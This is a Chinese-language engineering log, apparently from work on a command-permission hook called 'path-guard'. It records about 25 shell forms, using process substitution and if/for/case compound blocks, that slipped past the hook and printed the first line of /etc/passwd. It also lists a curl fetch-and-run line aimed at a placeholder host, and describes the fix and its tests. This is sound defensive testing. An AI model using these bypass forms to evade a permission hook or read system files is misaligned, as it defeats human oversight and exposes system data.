# 2026-12-28 进程替换 `<(...)` / `>(...)` 与复合命令（`if/then/fi`、`for/done`、`case/esac`）：真机都打印 `##`，守卫四路全漏（path-guard）

## 一 读数（本机现取，python 3.9.6 / node 22.22.3 / macOS 27.0.1 arm64，日志 `/tmp/ps-exec-1235/real.log` 29 条 + `real2.log` 28 条）

上一节 §五百零七 写下的残留里点名的两条：**进程替换**与**复合命令**。真机实测，25 条形打印 `##`（/etc/passwd 首行）：

| # | 命令 | 修前守卫 | 真机 |
| --- | --- | --- | --- |
| S2 | `python3 <(echo 'import os; os.system("head -1 /etc/passwd")')` | allow | 打印 `##` |
| S6 | `python3 < <(echo '…同上…')` | allow | 打印 `##` |
| S4 | `python3 <(cat <<'EOF' … EOF)` | allow | 打印 `##` |
| S4b | `python3 < <(cat <<'EOF' … EOF)` | allow | 打印 `##` |
| S4sh | `sh <(cat <<'EOF' … EOF)` | **deny**（修前已是） | 打印 `##` |
| S4node | `node <(cat <<'EOF' … EOF)` | allow | 打印 `##` |
| S9 | `python3 <(printf 'import os; …')` | allow | 打印 `##` |
| S10 | `bash <(echo 'head -1 /etc/passwd')` | allow | 打印 `##` |
| S11 | `python3 <(echo '…'; true)` | allow | 打印 `##` |
| S5 | `cat <<'EOF' > >(python3)` | allow | 打印 `##` |
| S5sh | `cat <<'EOF' > >(sh)` | **deny**（修前已是） | 打印 `##` |
| S5node | `cat <<'EOF' > >(node)` | allow | 打印 `##` |
| S5f | `cat <<'EOF' > >(python3 -)` | allow | 打印 `##` |
| S5g | `cat <<'EOF' \| tee f > >(python3)` | allow | 打印 `##` |
| S5h | `cat <<'EOF' > >(python3 -) 2>/dev/null` | allow | 打印 `##` |
| K1 | `cat <<'EOF' \| if true; then python3; fi` | allow | 打印 `##` |
| K2 | `cat <<'EOF' \| if true; then python3 -; fi` | allow | 打印 `##` |
| K3 | `cat <<'EOF' \| for i in 1; do python3; done` | allow | 打印 `##` |
| K4 | `cat <<'EOF' \| case x in x) python3;; esac` | allow | 打印 `##` |
| K5 | `if true; then python3; fi <<'EOF'` | allow | 打印 `##` |
| K6 | `cat <<'EOF' \| ( if true; then python3; fi )` | allow | 打印 `##` |
| C1 | `cd . && python3 <(echo 'import os; …')` | allow | 打印 `##` |
| C12 | `time python3 <(echo '…')` | allow | 打印 `##` |
| C13 | `env python3 <(echo '…')` | allow | 打印 `##` |
| C14 | `echo $(python3 <(echo '…'))` | allow | 打印 `##` |

对照组（真机量过，不该按程序文本读）：`python3 <(echo 'print(1)')` 打印 `1`；`bash <(echo 'echo hi')` 打印 `hi`；
`cat <(echo hi)` 打印 `hi`；`diff <(echo a) <(echo b)` 退出 1（输出 `1c1`）；`sort <(printf 'b\na\n')` 打印 `a`/`b`；
`cat <<'EOF' > >(grep hi)` 打印 `hi`；`cat <<'EOF' > >(tee f)` 打印 `hi`；`cat <<'EOF' > >(python3 -c 'print(1)')` 打印 `1`；
`cat <<'EOF' | if false; then echo no; fi` 打印 `hi hello`；`cat <<'EOF' | for i in 1; do grep hi; done` 打印 `hi`；
`cat <<'EOF' | ( echo hi )` 打印 `hi`；`python3 <(cat <<'EOF' print(1) EOF)` 打印 `1`；`python3 -c 'print(1)' <(echo x)` 打印 `1`；
`echo hi | python3 <(echo 'print(1)')` 打印 `1`；`if true; then python3 -c 'print(1)'; fi` 打印 `1`；
`cat <<'EOF' | while read l; do echo $l; done` 打印 `hi`。

**真机量了但不成立 / 保守面**：`python3 <(curl -s http://example.invalid/x.py)` 取不到（地址故意不可达，退出 0 无 stdout）
—— 修后按「读不出字面量」拒答（理由含 `process substitution`），不是真机打印的证据；
`python3 <(echo 'import os') <(echo 'os.system("head -1 /etc/passwd")')` 真机退出 0 无输出（两条替换各喂一半，python3 读的是
第一条的空程序），修后 deny（保守）；`cat <<'EOF' | while read l; do python3; done` 真机退出 1 无输出，修后 deny（保守）。

## 二 定因（三处）

1. **进程替换只被当成普通词**：`<(` / `>(` 里的那条命令不是命令位，词表没把它当读者，程序文本一个字没人读 ⇒ 裸 allow。
2. **进程替换那一半写正文时，读者在 `>(…)` 里**：`cat <<'EOF' > >(python3)` 的 heredoc 判据只沿 `|` 管道往下看，
   不看写出去的替换 ⇒ 正文没人读。
3. **复合命令的段切法不认**：`if … ; then … ; fi` / `for … ; do … ; done` / `case x in x) … ;; esac` 在第一个 `;`
   就断句，段里只剩 `if` / `then` / `fi` 之类的词（不在读者名单）⇒ 段里那条 `python3` 没人判。

## 三 修法（只改 `src/main/settings/path-guard-hook.ts` / `.test.ts`，未提交时 base 是 `e48be599d`）

- `processSubstitutionParts(text)`（新）：引号 / 转义 / `$'…'` 感知扫 `<(` `>(`，复用 `scanSubstitution` 配对括号；
  `<<`、`>>` 不算（判 `charAt(i - 1) === ch`），返回 `{ direction: 'in' | 'out', inner, start, end }`。
- `logicalLineEnd(text)`（新）：第一条逻辑行的结束（跳过 `\`+换行的续行）——进程替换只在第一条逻辑行里找，
  正文里的 `<(` 不算。
- `processSubstitutionLiteral(inner)`（新）：读得出字面量的三种写法 —— `echo '…'`（跳过 `-n`/`-e`/`-E`）、
  `printf '…'`（只有一个词且无 `%`）、`cat <<'EOF' … EOF`（正好一个 heredoc、`cat` 无操作数）；其余返回 null。
- `stdinProgramReader(text)`（新）：与 `stdinTargets` 同一份判据（`expandSplitStrings(shellWords(withoutRedirections(text)))`
  → `commandWordIndex` → 解释器 / shell 包装、无操作数、无 `-c` 程序），单独成函数只为分清「替换是程序」还是「替换只是参数」。
- `processSubstitutionTargets(command, level)`（新）：第一条逻辑行内的 `in` 方向替换用等长空白盖掉（下标不动，命令词回到
  词表；`< <(...)` 的重定向也交给 `withoutRedirections`）；按 `compoundPieces` 逐段看「这一段是不是读者」；是读者就把
  替换里的字面量按该语言的程序文本判（`programTargets` / `commandTargets`，同一套）；读不出字面量 ⇒ 拒答，理由
  `PROCESS_SUBSTITUTION_UNREAD`（文案含 `process substitution`）；不是读者的命令（`diff` / `sort` / `cat` / `grep -f`）
  一个字不判；命令替换里嵌套的替换（`echo $(python3 <(…))`）递归再判一遍（`MAX_WRAPPER_DEPTH` 封顶）。
- `compoundPieces(text)` / `stripCompoundLead(piece)` / `pipeStarts(text)` / `firstUnquoted(text, ch)` / `compoundTargets(text, body, level)`
  （新）：把 `;`、换行、`&&`、`||`、单个 `&`、单个 `|`（括号深度 0）切成段，`stripCompoundLead` 反复剥掉 `if` / `then` /
  `elif` / `else` / `do` / `while` / `until` / `select` / `{` / `(` 与 `}` / `)` 与 `case <词>`（`case` 跳模式列表到 `)`），
  每段交给 `stageReaderTargets`；`pipeStarts` 给出顶层竖线之后的位置（`| if true; then python3; fi`）。
- `stageReaderTargets` 加复合命令一支；`heredocTargets` 加三处：行首到标记前那块复合命令（`if true; then python3; fi <<'EOF'`）、
  管道后面的复合块（`| if true; then python3; fi`）、`>(…)` 读者（`cat <<'EOF' > >(python3)`，用 `stageReaderTargets`）；
  `commandTargets` 末尾挂 `processSubstitutionTargets`。
- 顺手更正两处过期注释（`<(…)` 不再是「具名残留」）。
- 新用例 **20 deny + 17 allow**（deny 新起一组循环，allow 追加进既有循环；该 test 块 83/59 → **103/76**），
  外加一条 `python3 <(curl …)` 的诚实拒答断言（`permissionDecisionReason` 含 `process substitution`）。

## 四 探针（`e48be599d` vs 本笔，29 条，`/tmp/ps-exec-1235/before.log` vs `after3.log`）

**19 allow→deny / 8 allow→allow / 2 deny→deny / 0 deny→allow**。`allow→deny` 的 19 条正是上表打印 `##` 的那些形
（表里 `sh` 的两条修前已 deny ⇒ `deny→deny`）；`allow→allow` 8 条是对照组。

第二组 28 条（`/tmp/ps-exec-1235/after-c2b.log` + `decisions-c2b.jsonl`，修后现取）：**7 deny / 21 allow**，
决策日志 28 条、`error` 0 条。其中 C1 / C12（`time`）/ C13（`env`）/ C14（`echo $(…)`）四条真机打印 `##` 已 deny，
C2（`<(curl …)`）按替换读不出拒答，C15（两条替换）与 C27（`while read … do python3`）保守 deny，其余全是无害形 allow。

## 五 门禁（本机现取，隔离树 `/tmp/ps-exec-1225`）

| 检查 | 结果 |
| --- | --- |
| `vitest run src/main/settings/path-guard-hook.test.ts` | **42 passed** |
| `vitest run src/main/settings` | 105 passed + 1 skipped files / **1590 passed**（3 skipped） |
| `prettier --check` / `eslint --no-cache` 两文件 | EXIT=0 / 0 problem |
| 双 `tsc --noEmit -p tsconfig.{node,web}.json --composite false`（8192 堆） | **EXIT=0 / EXIT=0** |
| 变异 6 次（段内不判复合 / heredoc 不看 `>(…)` / echo 字面量取 null / 不递归命令替换 / `&&` 只吃一个字 / 行首复合块不判） | **5 killed** + 1 等价（M5，见下）；补一次 M5b（`&&` 整支不切段）**killed** |
| `bash scripts/pre-push-checks.sh` | **EXIT=0**（敏感词零命中、新增文件 lint 0） |

**M5 等价的判据**：把 `&&` 的 `closePiece(i, i + 2)` 改成 `closePiece(i)` 后，下一段从第二个 `&` 开始，
而 `stripCompoundLead` 的 `/^[\s;|&]+/` 正好把它剥掉 ⇒ 行为不变（不是覆盖缺口）；为证实这一点另跑
M5b（把 `code === 38` 整支换成 `i += 1`）—— **1 failed | 41 passed**，说明 `&&` 切段这条路径确实被用例压住。

## 六 边界与具名残留

- 读不出字面量的程序来源（`python3 <(curl …)`、`python3 <(cat script.py)`）**保守拒答**，理由文案 `process substitution`；
  `diff <(…) <(…)`、`sort <(…)`、`grep -f <(…)`、`cat <(echo hi)` 等不是读者的命令不受影响（`<(...)` 只当参数）。
- `python3 <(echo 'a') <(echo 'b')`：两条替换各判各的 ⇒ 拆开各写半截程序仍 deny（真机无输出）。
- 复合块里 `;` 分隔的多条命令、嵌套 `if` 的重叠只走首条读者（`compoundTargets` 命中第一条就返回）。
- `$(cat <<'EOF' … EOF)` 这类命令替换里的 heredoc 仍不读（既有残留）。
- 上一轮具名残留不变：赋值两次 / 右侧表达式 / 元组 `args=(…)` / 名字绑名字 / 名字交给运算 / 列表拼接、非字面量
  shell 标志、`**kwargs`、f-string 插值、`[[` 条件里的 `<(…)`、`<<<` here-string、无终止符的 heredoc 体、
  多行进程替换（替换自己跨行）。

## 七 未办 / 下一轮第一步

- ① 本分支仍未推（`exec/1225-release-record`，`origin/main` 已到 `7e7d31d73`，merge-base `1ebc864a2`，
  非 fast-forward；cron 下 push 被拦）⇒ 用户 rebase 到 main 后按 40 位 SHA 复读 CI。
- ② 下一格候选：进程替换里跨行 / 多行替换；或 `env -S 'sh -c "python3 - <<EOF"'` 这类嵌套；
  或 `<(…)` 当 here-string 用（`<<< <(…)`）的反向形。
- ③ 待拍板四项不变：`exec/1223-a11y-chain` 33 笔是否并 main、M2 本地解析模型资产、空闲 python 内核回收策略、`$VAR` 展开。
